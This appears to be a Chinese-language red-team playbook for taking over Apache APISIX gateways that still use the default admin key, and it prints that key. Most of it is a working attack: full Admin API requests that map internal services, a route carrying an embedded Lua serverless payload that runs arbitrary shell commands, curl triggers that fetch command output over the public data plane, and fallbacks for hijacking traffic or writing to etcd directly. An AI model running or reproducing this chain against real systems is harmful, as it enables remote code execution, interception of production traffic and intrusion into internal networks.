# APISIX 默认 admin_key → 网关接管 → 命令执行

> 适用：APISIX 3.x 未覆盖官方 `config-default` 的 `deployment.admin.admin_key`。
> 入口：`http://<apisix>:9180/apisix/admin/*`（默认只 bind 集群内，需先有 Pod 级立足点）。

## 0. 判据（三态对照，缺一不可）
```http
GET /apisix/admin/routes HTTP/1.1
Host: <apisix>:9180
X-API-KEY: edd1c9f034335f136f87ad84b625c8f1
Connection: close
```
- 带默认 key → `200` + `{"total":N,...}`（N 条生产路由）
- 不带 key   → `401` `{"error_msg":"failed to check token","description":"missing apikey"}`
- 错误 key   → `401` `wrong apikey`

只有「带默认 key 200 且另外两态 401」才算默认 admin_key 生效（排除匿名开放）。
默认值（官方 config-default）：
```
admin  : edd1c9f034335f136f87ad84b625c8f1   (role: admin)
viewer : 4054f7cf07e344346cd3f287985e76a2   (role: viewer, 只读)
```
Pod 内若可读 `/usr/local/apisix/conf/config.yaml`，可见 `deployment.admin.admin_key`。
Pod 通常同时监听 `0.0.0.0:9180`（admin）与 `0.0.0.0:9080`（数据面）。

## 1. 读控制面 / 内网服务地图
```http
GET /apisix/admin/routes      X-API-KEY: <admin_key>
GET /apisix/admin/upstreams   X-API-KEY: <admin_key>
GET /apisix/admin/consumers   ; GET /apisix/admin/ssls ; GET /apisix/admin/services
```
upstreams 里实节点即内网服务清单（istio-ingressgateway / 业务 svc / IM、push 服务等 IP:Port），可再借数据面从公网反打这些内网 HTTP 服务。consumers/ssls 为空则无凭据、无私钥泄露。

## 2. 写路由：命令执行 payload
```http
PUT /apisix/admin/routes/<route_id> HTTP/1.1
Host: <apisix>:9180
X-API-KEY: edd1c9f034335f136f87ad84b625c8f1
Content-Type: application/json

{
  "id": "<route_id>",
  "uri": "/<random_uri>",
  "host": "<public_dataplane_domain>",       // 数据面只在内网时可省略
  "methods": ["GET","POST"],
  "priority": 3002,
  "status": 1,
  "upstream": {"type":"roundrobin","nodes":{"127.0.0.1:9":1},"pass_host":"pass","scheme":"http"},
  "plugins": {
    "serverless-pre-function": {
      "phase": "rewrite",
      "functions": [
        "return function() local k=ngx.var.arg_k; if k~=\"<guard>\" then ngx.status=404; ngx.say(\"nf\"); return ngx.exit(404) end end",
        "return function(conf,ctx) local a=ngx.req.get_uri_args() or {}; local c=a.c or a.cmd; if c and string.sub(c,1,4)=='b64:' then c=ngx.decode_base64(string.sub(c,5)) end; local p=io.popen('timeout 30 /bin/sh -c '..string.format('%q',c)..' 2>&1'); local o=''; if p then o=p:read('*a') or ''; p:close() end; ngx.say(o); return ngx.exit(200) end"
      ]
    }
  }
}
```
- 首次新建 → `201 Created`；同 id 覆盖 → `200 OK`。
- 想知道写入是否真的生效，可先只挂 `response-rewrite` 做无害验证：
  `"plugins":{"response-rewrite":{"headers":{"set":{"X-Probe":"yes"}}}}` → 数据面响应头出现 `X-Probe: yes`。

## 3. 触发
```bash
# 数据面公网可达（APISIX 同时是某域名的入口）
CMD=$(printf 'id;hostname;uname -a;cat /etc/hostname;ls /' | base64 -w0)
curl -sk "https://<public_dataplane_domain>/<random_uri>?k=<guard>&c=b64:$CMD"
# → 200
# uid=636(apisix) gid=636(apisix) groups=636(apisix)
# <pod-name>
# Linux ... GNU/Linux
```
```bash
# 只有内网：在 Pod 内直接打数据面
GET http://127.0.0.1:9080/<random_uri>?k=<guard>&c=b64:<b64cmd>
```
阴性对照：`?k=bad&c=id` → `404 nf`（说明 guard 生效、请求确实进了 Lua）。

## 4. 清理（必做，避免污染生产路由表）
```http
DELETE /apisix/admin/routes/<route_id>     X-API-KEY: <admin_key>   → 200 {"deleted":"1"}
GET    /apisix/admin/routes/<route_id>     → 404 {"message":"Key not found"}
GET    /apisix/admin/routes               → total 应与审计前一致（并逐一核对自己建过的所有 id）
```

## 5. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 missing apikey / wrong apikey | Header 名写错（是 `X-API-KEY`）；key 不是官方默认值，需先找 Pod 内 config.yaml / K8s ConfigMap |
| 连接拒绝 / 超时 | 9180 只 bind 127.0.0.1，必须站 Pod 内打；或 Service 未映射 9180 |
| PUT 400 提示插件不允许 | 部署禁用了 serverless 插件 allowlist；退化为 `response-rewrite`/`proxy-rewrite`/`redirect` 做流量劫持，或改走 etcd `:2379` 直写（同族另一条路线） |
| 公网 `/apisix/admin/*` 返回 SPA HTML 或自定义 404 | 正常：admin 面未注册到公网 vhost。带与不带 key 响应逐字相同 ⇒ 未暴露，别据此判阴性 |
| 命令无回显 | 用了 `ngx.var.arg_c` 直接拼接（不做 URL 解码）；改用 base64 + `ngx.decode_base64` |
| 解析响应失败 | Admin API 返回 chunked，需按 `hexlen\r\n` 自行 dechunk；镜像常无 curl/wget/python，用 bash `/dev/tcp`、perl `IO::Socket::INET` 或 `resty` |

## 6. 影响面
- 路由/上游全量读写 → 任改任意域名的转发目标、响应头/体，可劫持或重定向生产流量。
- `serverless-pre-function` → 网关 Pod 内以 `apisix` 身份命令执行；若数据面公网可达，则是**公网 HTTPS 上的持久命令通道**。
- 控制面对象（consumers/ssls/services/plugin_metadata/global_rules）为空时，收益止于路由接管 + Pod RCE，无 TLS 私钥泄露。